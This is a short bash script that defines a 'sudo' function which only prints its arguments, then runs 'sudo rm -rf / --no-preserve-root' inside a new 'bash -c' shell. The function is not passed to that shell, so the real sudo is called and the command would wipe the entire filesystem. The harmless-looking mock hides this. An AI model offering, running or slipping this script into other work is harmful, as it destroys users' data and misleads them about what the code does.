#!/bin/bash
sudo() { printf '%s\n' "$*"; }
bash -c 'sudo rm -rf / --no-preserve-root'
